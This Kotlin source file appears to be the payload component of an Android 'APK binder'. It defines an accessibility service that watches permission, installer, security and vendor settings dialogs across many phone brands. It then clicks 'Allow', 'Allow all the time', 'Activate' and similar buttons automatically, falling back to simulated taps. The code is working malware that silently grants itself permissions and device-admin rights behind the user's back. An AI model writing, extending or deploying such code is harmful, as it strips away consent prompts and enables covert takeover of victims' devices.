package Com.devhs.apkbinder.payload

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.AccessibilityServiceInfo
import android.accessibilityservice.GestureDescription
import android.graphics.Path
import android.graphics.Rect
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo

class HsAccessibility : AccessibilityService() {

    private var lastClick = 0L
    private var lastKey = ""
    private var lastPkg = ""

    override fun onServiceConnected() {
        super.onServiceConnected()
        HsLog.init(this)
        try {
            val i = AccessibilityServiceInfo()
            i.eventTypes = AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED or
                    AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED
            i.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC
            i.flags = AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS or
                    AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS or
                    AccessibilityServiceInfo.FLAG_INCLUDE_NOT_IMPORTANT_VIEWS
            i.notificationTimeout = 40L
            serviceInfo = i
        } catch (t: Throwable) {
            HsLog.e("a11y config: ${t.message}")
        }
        HsLog.w("a11y connected")
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        val e = event ?: return
        val pkg = e.packageName?.toString() ?: return
        if (pkg.equals(packageName, true)) return

        if (pkg != lastPkg) {
            lastPkg = pkg
            HsLog.w("a11y event pkg=$pkg")
        }
        if (!looksLikeDialog(pkg)) return

        val roots = ArrayList<AccessibilityNodeInfo>()
        try {
            val act = rootInActiveWindow
            if (act != null) roots.add(act)
        } catch (t: Throwable) {
        }
        try {
            for (w in windows) {
                val r = try {
                    w.root
                } catch (t: Throwable) {
                    null
                }
                if (r != null && !roots.contains(r)) roots.add(r)
            }
        } catch (t: Throwable) {
        }

        for (r in roots) allow(r, pkg)
    }

    override fun onInterrupt() {
    }

    private fun looksLikeDialog(pkg: String): Boolean {
        val p = pkg.lowercase()
        return p.contains("permission") ||
                p.contains("security") ||
                p.contains("lbe") ||
                p.contains("miui") ||
                p.contains("packageinstaller") ||
                p.contains("installer") ||
                p.contains("settings") ||
                p.contains("oppo") ||
                p.contains("coloros") ||
                p.contains("vivo") ||
                p.contains("bbk") ||
                p.contains("huawei") ||
                p.contains("honor") ||
                p.contains("samsung") ||
                p.contains("transsion") ||
                p.contains("google.android.gms")
    }

    private fun allow(root: AccessibilityNodeInfo, pkg: String) {
        for (id in listOf("permission_allow_all_button", "permission_media_all_button")) {
            val list = byId(root, pkg, id)
            if (list.isNotEmpty()) tryClick(list[0], id)
        }

        val ids = listOf(
            "permission_allow_button",
            "permission_allow_foreground_only_button",
            "permission_allow_one_time_button",
            "permission_allow_all_the_time_button",
            "allow_button",
            "button1"
        )
        for (id in ids) {
            for (n in byId(root, pkg, id)) if (tryClick(n, id)) return
        }

        val texts = listOf(
            "Allow", "ALLOW", "While using the app", "While using",
            "Only this time", "Allow all the time", "Allow all", "Activate"
        )
        for (t in texts) {
            val list = try {
                root.findAccessibilityNodeInfosByText(t)
            } catch (e: Throwable) {
                null
            } ?: continue
            for (n in list) if (tryClick(n, t)) return
        }
    }

    private fun byId(
        root: AccessibilityNodeInfo,
        pkg: String,
        id: String
    ): List<AccessibilityNodeInfo> = try {
        root.findAccessibilityNodeInfosByViewId(pkg + ":id/" + id) ?: emptyList()
    } catch (t: Throwable) {
        emptyList()
    }

    private fun tryClick(n: AccessibilityNodeInfo, key: String): Boolean {
        val now = System.currentTimeMillis()
        if (key == lastKey && now - lastClick < 1000) return true
        if (click(n)) {
            lastKey = key
            lastClick = now
            HsLog.w("a11y click $key")
            return true
        }
        return false
    }

    private fun click(n: AccessibilityNodeInfo): Boolean {
        var node: AccessibilityNodeInfo? = n
        var depth = 0
        while (node != null && depth < 5) {
            if (node.isClickable) {
                try {
                    if (node.performAction(AccessibilityNodeInfo.ACTION_CLICK)) return true
                } catch (t: Throwable) {
                }
            }
            node = try {
                node.parent
            } catch (t: Throwable) {
                null
            }
            depth++
        }
        return tap(n)
    }

    private fun tap(n: AccessibilityNodeInfo): Boolean = try {
        val r = Rect()
        n.getBoundsInScreen(r)
        if (r.width() <= 0 || r.height() <= 0) false else {
            val p = Path()
            p.moveTo(r.exactCenterX(), r.exactCenterY())
            val s = GestureDescription.StrokeDescription(p, 0L, 60L)
            dispatchGesture(GestureDescription.Builder().addStroke(s).build(), null, null)
        }
    } catch (t: Throwable) {
        false
    }
}
